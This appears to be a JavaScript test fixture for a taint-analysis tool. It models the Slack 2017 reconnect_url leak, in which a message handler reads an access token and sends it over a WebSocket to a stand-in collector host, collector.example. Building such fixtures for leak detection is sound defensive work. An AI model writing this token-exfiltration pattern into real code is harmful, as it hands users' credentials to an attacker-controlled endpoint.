// Taint fixture 24: WebSocket exfiltration — LEAK (websocket-exfiltration,
// PARTIALLY_RESOLVED). Slack 2017 pattern (reconnect_url): a tainted
// token is sent over a WebSocket to an attacker-influenced URL.
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  const token = event.data.access_token;
  const ws = new WebSocket('wss://collector.example/socket');
  ws.send(JSON.stringify({ token: token }));
});
